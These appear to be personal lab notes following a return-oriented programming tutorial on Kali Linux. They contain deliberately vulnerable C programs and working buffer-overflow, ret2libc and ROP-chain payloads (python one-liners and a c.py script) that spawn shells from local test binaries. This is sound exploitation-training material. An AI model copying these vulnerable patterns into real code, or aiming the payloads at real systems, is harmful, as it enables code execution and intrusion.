https://codearcana.com/posts/2013/05/28/introduction-to-return-oriented-programming-rop.html#fnref-2

cat a.c<br>
`void not_called() {`<br>
    `printf("Enjoy your shell!\n");`<br>
    `system("/bin/bash");`<br>
`}`<br>
<br>
`void vulnerable_function(char* string) {`<br>
    `char buffer[100];`<br>
    `strcpy(buffer, string);`<br>
`}`<br>
<br>
`int main(int argc, char** argv) {`<br>
    `vulnerable_function(argv[1]);`<br>
    `return 0;`<br>
`}`<br>
<br>

$ gcc -m32 a.c -o a.out<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ file a    <br>
a: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=413a1521d0baea552a59d716a99ba54257571361, for GNU/Linux 3.2.0, not stripped<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ checksec a.out <br>
[*] '/home/kali/rop/a.out'<br>
    Arch:     i386-32-little<br>
    RELRO:    Partial RELRO<br>
    Stack:    No canary found<br>
    NX:       NX enabled<br>
    PIE:      PIE enabled<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a.out $(cyclic 200)<br>
zsh: segmentation fault  ./a.out $(cyclic 200)<br>
                                                                                                                            
┌──(kali㉿kali)-[~/rop]<br>
└─$ sudo dmesg |tail -n 2<br>
[sudo] password for kali: <br>

[118822.709382] a.out[993030]: segfault at 62616164 ip 0000000062616164 sp 00000000ffffcf70 error 14 in libc.so.6[f7c00000+22000] likely on CPU 1 (core 1, socket 0)<br>
[118822.709618] Code: Unable to access opcode bytes at 0x6261613a.<br>
                                                                                                                                                                                                                                                  
┌──(kali㉿kali)-[~/rop]<br>
└─$ cyclic -l 0x62616164<br>
112<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q a.out<br>
Reading symbols from a.out...<br>
(No debugging symbols found in a.out)<br>
gdb-peda$ disas vulnerable_function <br>
Dump of assembler code for function vulnerable_function:<br>
   0x000011e9 <+0>:     push   ebp<br>
   0x000011ea <+1>:     mov    ebp,esp<br>
   0x000011ec <+3>:     push   ebx<br>
   0x000011ed <+4>:     sub    esp,0x74<br>
   0x000011f0 <+7>:     call   0x1252 <__x86.get_pc_thunk.ax><br>
   0x000011f5 <+12>:    add    eax,0x2dff<br>
   0x000011fa <+17>:    sub    esp,0x8<br>
   0x000011fd <+20>:    push   DWORD PTR [ebp+0x8]<br>
   0x00001200 <+23>:    lea    edx,[ebp-0x6c]<br>
   0x00001203 <+26>:    push   edx<br>
   0x00001204 <+27>:    mov    ebx,eax<br>
   0x00001206 <+29>:    call   0x1040 <strcpy@plt><br>
   0x0000120b <+34>:    add    esp,0x10<br>
   0x0000120e <+37>:    nop<br>
   0x0000120f <+38>:    mov    ebx,DWORD PTR [ebp-0x4]<br>
   0x00001212 <+41>:    leave<br>
   0x00001213 <+42>:    ret<br>
End of assembler dump.<br>
gdb-peda$ p not_called <br>
$1 = {<text variable, no debug info>} 0x11ad <not_called><br>
gdb-peda$ <br>

$ ./a.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xad\x11\x00\x00"')"<br>
Enjoy your shell!<br>

$ ./a.out "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xad\x11\x00\x00")')"<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a.out "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xad\x11\x00\x00")')"<br>
zsh: segmentation fault  ./a.out <br>
                                                                                                                            
┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xad\x11\x00\x00"')"      <br>                          
zsh: segmentation fault  ./a.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xad\x11\x00\x00"')"<br>

**Disable PIE mode to make 32-bit absolute addressing work**

$gcc -fno-pie -no-pie -m32 a.c -o a.out<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ file a    <br>
a: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=413a1521d0baea552a59d716a99ba54257571361, for GNU/Linux 3.2.0, not stripped<br>
                                                                                                                            
┌──(kali㉿kali)-[~/rop]<br>
└─$ checksec a     <br>
[*] '/home/kali/rop/a'<br>
    Arch:     i386-32-little<br>
    RELRO:    Partial RELRO<br>
    Stack:    No canary found<br>
    NX:       NX enabled<br>
    PIE:      No PIE (0x8048000)<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q a       <br>                   
Reading symbols from a...<br>
(No debugging symbols found in a)<br>
gdb-peda$ disas main<br>
Dump of assembler code for function main:<br>
   0x080491ba <+0>:     lea    ecx,[esp+0x4]<br>
   0x080491be <+4>:     and    esp,0xfffffff0<br>
   0x080491c1 <+7>:     push   DWORD PTR [ecx-0x4]<br>
   0x080491c4 <+10>:    push   ebp<br>
   0x080491c5 <+11>:    mov    ebp,esp<br>
   0x080491c7 <+13>:    push   ecx<br>
   0x080491c8 <+14>:    sub    esp,0x4<br>
   0x080491cb <+17>:    mov    eax,ecx<br>
   0x080491cd <+19>:    mov    eax,DWORD PTR [eax+0x4]<br>
   0x080491d0 <+22>:    add    eax,0x4<br>
   0x080491d3 <+25>:    mov    eax,DWORD PTR [eax]<br>
   0x080491d5 <+27>:    sub    esp,0xc<br>
   0x080491d8 <+30>:    push   eax<br>
   0x080491d9 <+31>:    call   0x804919f <vulnerable_function><br>
   0x080491de <+36>:    add    esp,0x10<br>
   0x080491e1 <+39>:    mov    eax,0x0<br>
   0x080491e6 <+44>:    mov    ecx,DWORD PTR [ebp-0x4]<br>
   0x080491e9 <+47>:    leave<br>
   0x080491ea <+48>:    lea    esp,[ecx-0x4]<br>
   0x080491ed <+51>:    ret<br>
End of assembler dump.<br>
gdb-peda$ print not_called <br>
$1 = {<text variable, no debug info>} 0x8049176 <not_called><br>
gdb-peda$ <br>

$ ./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x76\x91\x04\x08"')"<br>
Enjoy your shell!<br>
$ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x76\x91\x04\x08")')"<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x76\x91\x04\x08"')"<br>
Enjoy your shell!<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ $ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x76\x91\x04\x08")')"    <br>                
$: command not found<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x76\x91\x04\x08")')" <br>                   
Enjoy your shell!<br>

## Calling arguments(direct call system("/bin/sh"))

`char* not_used = "/bin/sh";`<br>
<br>
`void not_called() {`<br>
    `printf("Not quite a shell...\n");`<br>
    `system("/bin/date");`<br>
`}`<br>
<br>
`void vulnerable_function(char* string) {`<br>
    `char buffer[100];`<br>
    `strcpy(buffer, string);`<br>
`}`<br>
<br>
`int main(int argc, char** argv) {`<br>
    `vulnerable_function(argv[1]);`<br>
    `return 0;`<br>
`}`<br>
<br>
┌──(kali㉿kali)-[~/rop]<br>
└─$ gcc -m32 -fno-pie -no-pie b.c -o b<br>
<br>
┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q b<br>
Reading symbols from b...<br>
(No debugging symbols found in b)<br>
gdb-peda$ print 'system@plt'<br>
$1 = {<text variable, no debug info>} 0x8049060 <system@plt><br>
gdb-peda$ print (char*)not_used<br>
$2 = 0x804a008 "/bin/sh"<br>
gdb-peda$ <br>

./b.out "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x60\x90\x04\x08" + "CCCC" + "\x08\xa0\x04\x08"')"<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./b "$(python2 -c 'print "A"*0x6c + "BBBB" + "\x60\x90\x04\x08" + "CCCC" + "\x08\xa0\x04\x08"')"   <br>                 
$ id<br>
gdb-peda$ ropgadget<br>
ret = 0x804900a<br>
popret = 0x804901e<br>
addesp_12 = 0x804901b<br>
addesp_16 = 0x80490e2<br>
./b.out "$(python -c 'import sys; sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x60\x90\x04\x08" + b"\x1e\x90\x04\x08" + b"\x08\xa0\x04\x08")')"<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./b "$(python -c 'import sys; sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\x60\x90\x04\x08" + b"\x1e\x90\x04\x08" + b"\x08\xa0\x04\x08")')"<br>
$ <br>

## Return to libc

┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q a    <br>
Reading symbols from a...<br>
(No debugging symbols found in a)<br>
gdb-peda$ b* main<br>
Breakpoint 1 at 0x80491ba<br>
gdb-peda$ r<br>
Starting program: /home/kali/rop/a <br>
Breakpoint 1, 0x080491ba in main ()<br>
gdb-peda$ print system<br>
$1 = {<text variable, no debug info>} 0xf7c4c7b0 <system><br>
gdb-peda$ find /bin/sh<br>
Searching for '/bin/sh' in: None ranges<br>
Found 1 results, display max 1 items:<br>
libc.so.6 : 0xf7db5faa ("/bin/sh")<br>
gdb-peda$ <br>

**ulimit -s unlimited lets the stack grow unlimited**<br>
./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xb0\xc7\xc4\xf7" + "CCCC" + "\xaa\x5f\xdb\xf7"')"<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a "$(python2 -c 'print "A"*0x6c + "BBBB" + "\xb0\xc7\xc4\xf7" + "CCCC" + "\xaa\x5f\xdb\xf7"')"   <br>                     
$<br>
./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xb0\xc7\xc4\xf7" + b"CCCC" + b"\xaa\x5f\xdb\xf7")')"<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./a "$(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xb0\xc7\xc4\xf7" + b"CCCC" + b"\xaa\x5f\xdb\xf7")')"<br>
$ <br>

## Chaining functions
`$ cat c.c`<br>
`char string[100];`<br>
<br>
`void exec_string() {`<br>
    `system(string);`<br>
`}`<br>
<br>
`void add_bin(int magic) {`<br>
    `if (magic == 0xdeadbeef) {`<br>
        `strcat(string, "/bin");`<br>
    `}`<br>
`}`<br>
<br>
`void add_sh(int magic1, int magic2) {`<br>
    `if (magic1 == 0xcafebabe && magic2 == 0x0badf00d) {`<br>
        `strcat(string, "/sh");`<br>
    `}`<br>
`}`<br>
<br>
`void vulnerable_function(char* string) {`<br>
    `char buffer[100];`<br>
    `strcpy(buffer, string);`<br>
`}`<br>
<br>
`int main(int argc, char** argv) {`<br>
    `string[0] = 0;`<br>
    `vulnerable_function(argv[1]);`<br>
    `return 0;`<br>
`}`<br>
**the goal is to call add_bin, then add_sh, then exec_string.** 

┌──(kali㉿kali)-[~/rop]<br>
└─$ gcc -m32 -fno-pie -no-pie c.c -o c<br>
┌──(kali㉿kali)-[~/rop]<br>
└─$ file c      <br>                                                                                                            
c: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=3e7178ee0e5ed50cd8c956dff7312df28a86ec34, for GNU/Linux 3.2.0, not stripped<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ checksec c     <br>                                                                                                         
[*] '/home/kali/rop/c'<br>
    Arch:     i386-32-little<br>
    RELRO:    Partial RELRO<br>
    Stack:    No canary found<br>
    NX:       NX enabled<br>
    PIE:      No PIE (0x8048000)<br>
 
┌──(kali㉿kali)-[~/rop]<br>
└─$   <br>  
| <address of exec_string>     |<br>
| 0x0badf00d                   |<br>
| 0xcafebabe                   |<br>
| <address of pop; pop; ret>   |<br>
| <address of add_sh>          |<br>
| 0xdeadbeef                   |<br>
| <address of pop; ret>        |<br>
| <address of add_bin>         |<br>
| 0x42424242 (fake saved %ebp) |<br>
| 0x41414141 ...               |<br>
|   ... (0x6c bytes of 'A's)   |<br>
|   ... 0x41414141             |<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q c<br>
Reading symbols from c...<br>
(No debugging symbols found in c)<br>
gdb-peda$ b *main<br>
Breakpoint 1 at 0x8049211<br>
gdb-peda$ r<br>
Starting program: /home/kali/rop/c <br>

gdb-peda$ ropgadget<br>
ret = 0x804900a<br>
popret = 0x804901e<br>
addesp_12 = 0x804901b<br>
addesp_16 = 0x80490e2<br>
gdb-peda$ p add_sh<br>
$1 = {<text variable, no debug info>} 0x80491c0 <add_sh><br>
gdb-peda$ p add_bin<br>
$2 = {<text variable, no debug info>} 0x804918f <add_bin><br>
gdb-peda$ p exec_string<br>
$3 = {<text variable, no debug info>} 0x8049176 <exec_string><br>
gdb-peda$ <br>
gdb-peda$ vmmap<br>
Start      End        Perm      Name<br>
0x08048000 0x08049000 r--p      /home/kali/rop/c<br>
0x08049000 0x0804a000 r-xp      /home/kali/rop/c<br>
0x0804a000 0x0804b000 r--p      /home/kali/rop/c<br>
0x0804b000 0x0804c000 r--p      /home/kali/rop/c<br>
0x0804c000 0x0804d000 rw-p      /home/kali/rop/c<br>
0xf7c00000 0xf7c22000 r--p      /usr/lib32/libc.so.6<br>
0xf7c22000 0xf7d9b000 r-xp      /usr/lib32/libc.so.6<br>
0xf7d9b000 0xf7e1b000 r--p      /usr/lib32/libc.so.6<br>
0xf7e1b000 0xf7e1d000 r--p      /usr/lib32/libc.so.6<br>
0xf7e1d000 0xf7e1e000 rw-p      /usr/lib32/libc.so.6<br>
0xf7e1e000 0xf7e28000 rw-p      mapped<br>
0xf7fc1000 0xf7fc3000 rw-p      mapped<br>
0xf7fc3000 0xf7fc7000 r--p      [vvar]<br>
0xf7fc7000 0xf7fc9000 r-xp      [vdso]<br>
0xf7fc9000 0xf7fca000 r--p      /usr/lib32/ld-linux.so.2<br>
0xf7fca000 0xf7fed000 r-xp      /usr/lib32/ld-linux.so.2<br>
0xf7fed000 0xf7ffb000 r--p      /usr/lib32/ld-linux.so.2<br>
0xf7ffb000 0xf7ffd000 r--p      /usr/lib32/ld-linux.so.2<br>
0xf7ffd000 0xf7ffe000 rw-p      /usr/lib32/ld-linux.so.2<br>
0xfffdd000 0xffffe000 rw-p      [stack]<br>
gdb-peda$ ropgadget /usr/lib32/libc.so.6<br>
ret = 0xf7c230aa<br>
addesp_4 = 0xf7c243bb<br>
popret = 0xf7c231f5<br>
pop2ret = 0xf7c231f4<br>
pop3ret = 0xf7c2352b<br>
pop4ret = 0xf7c237df<br>
addesp_8 = 0xf7c37ad5<br>
addesp_12 = 0xf7c23de2<br>

`$ cat c.py`<br>

`┌──(kali㉿kali)-[~/rop]`<br>
`└─$ cat c.py   <br>                                                                                                             `
`#!/usr/bin/env python`<br>
`import sys`<br>
`import os`<br>
`import struct`<br>

`# These values were found with `objdump -d a.out`.<br>`
`pop_ret = 0x804901e`<br>
`pop_pop_ret = 0xf7c231f4`<br>
`exec_string = 0x8049176`<br>
`add_bin = 0x804918f`<br>
`add_sh = 0x80491c0`<br>

`# First, the buffer overflow.`<br>
`payload =  b"A"*0x6c`<br>
`payload += b"BBBB"`<br>

`# The add_bin(0xdeadbeef) gadget.`<br>
`payload += struct.pack("I", add_bin)`<br>
`payload += struct.pack("I", pop_ret)`<br>
`payload += struct.pack("I", 0xdeadbeef)`<br>

`# The add_sh(0xcafebabe, 0x0badf00d) gadget.`<br>
`payload += struct.pack("I", add_sh)`<br>
`payload += struct.pack("I", pop_pop_ret)`<br>
`payload += struct.pack("I", 0xcafebabe)`<br>
`payload += struct.pack("I", 0xbadf00d)`<br>

`# Our final destination.`<br>
`payload += struct.pack("I", exec_string)`<br>

`sys.stdout.buffer.write(payload)`<br>

`# not work `<br>
`#print(payload) `<br>
`#os.system("./c \"%s\"" % payload)`<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./c $(./c.py)     <br>                                                                                                     
$<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ ./c $(./c.py)   <br>                                                                                                       
$<br>

## Circumvent for bash to drop privileges

┌──(kali㉿kali)-[~/rop]<br>
└─$ cat d.c         <br>                                                                                                       
`#include <unistd.h>`<br>

`void vulnerable_read() {`<br>
    `char buffer[100];`<br>
    `read(STDIN_FILENO, buffer, 200);`<br>
`}`<br>

`int main(int argc, char** argv) {`<br>
    `vulnerable_read();`<br>
    `return 0;`<br>
`}`<br>

┌──(kali㉿kali)-[~/rop]<br>
└─$ gdb -q d      <br>                                                                                                          
Reading symbols from d...<br>
(No debugging symbols found in d)<br>
gdb-peda$ b* main<br>
Breakpoint 1 at 0x8049175<br>
gdb-peda$ r<br>
Starting program: /home/kali/rop/d <br>
[Thread debugging using libthread_db enabled]<br>
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".<br>
Warning: 'set logging off', an alias for the command 'set logging enabled', is deprecated.<br>
Use 'set logging enabled off'.<br>

Warning: 'set logging on', an alias for the command 'set logging enabled', is deprecated.<br>
Use 'set logging enabled on'.<br>

[----------------------------------registers-----------------------------------]<br>
EAX: 0x8049175 (<main>: push   ebp)<br>
EBX: 0xf7e1cff4 --> 0x21cd8c <br>
ECX: 0x2a5f15a8 <br>
EDX: 0xffffd060 --> 0xf7e1cff4 --> 0x21cd8c <br>
ESI: 0x804bf04 --> 0x8049120 (<__do_global_dtors_aux>:  endbr32)<br>
EDI: 0xf7ffcb80 --> 0x0 <br>
EBP: 0x0 <br>
ESP: 0xffffd03c --> 0xf7c23295 (add    esp,0x10)<br>
EIP: 0x8049175 (<main>: push   ebp)<br>
EFLAGS: 0x246 (carry PARITY adjust ZERO sign trap INTERRUPT direction overflow)<br>
[-------------------------------------code-------------------------------------]<br>
   0x8049172 <vulnerable_read+28>:      nop<br>
   0x8049173 <vulnerable_read+29>:      leave<br>
   0x8049174 <vulnerable_read+30>:      ret<br>
=> 0x8049175 <main>:    push   ebp<br>
   0x8049176 <main+1>:  mov    ebp,esp<br>
   0x8049178 <main+3>:  and    esp,0xfffffff0<br>
   0x804917b <main+6>:  call   0x8049156 <vulnerable_read><br>
   0x8049180 <main+11>: mov    eax,0x0<br>
[------------------------------------stack-------------------------------------]<br>
0000| 0xffffd03c --> 0xf7c23295 (add    esp,0x10)<br>
0004| 0xffffd040 --> 0x1 <br>
0008| 0xffffd044 --> 0xffffd0f4 --> 0xffffd2be ("/home/kali/rop/d")<br>
0012| 0xffffd048 --> 0xffffd0fc --> 0xffffd2cf ("SHELL=/usr/bin/zsh")<br>
0016| 0xffffd04c --> 0xffffd060 --> 0xf7e1cff4 --> 0x21cd8c <br>
0020| 0xffffd050 --> 0xf7e1cff4 --> 0x21cd8c <br>
0024| 0xffffd054 --> 0x8049175 (<main>: push   ebp)<br>
0028| 0xffffd058 --> 0x1 <br>
[------------------------------------------------------------------------------]<br>
Legend: code, data, rodata, value<br>

Breakpoint 1, 0x08049175 in main ()<br>
gdb-peda$ p execlp<br>
$1 = {<text variable, no debug info>} 0xf7ce00e0 <execlp><br>
gdb-peda$ x/s main<br>
0x8049175 <main>:       "U\211\345\203\344\360\350\326\377\377\377\270"<br>
gdb-peda$ <br>

| 0x0 (NULL)                              |<br>
| 0x80483fa <address of the weird string> |<br>
| 0x80483fa <address of the weird string> |<br>
| 0xf7ce00e0 <address of execlp>          |<br>
| 0x42424242 <fake old %ebp>              |<br>
| 0x41414141 ...                          |<br>
|   ... (0x6c bytes of 'A's)              |<br>
|   ... 0x41414141                        |<br>

$ cat <(python2 -c 'print "A"*0x6c + "BBBB" + "\xe0\x00\xce\xf7" + "\xfa\x83\x04\x08"*2 + "\x00\x00\x00\x00"') - | ./d<br>

$ cat <(python -c 'import sys;sys.stdout.buffer.write(b"A"*0x6c + b"BBBB" + b"\xe0\x00\xce\xf7" + b"\xfa\x83\x04\x08"*2 + b"\x00\x00\x00\x00")') - | strace ./d<br>

#**cat <(echo ls) - | bash.** #keep <br>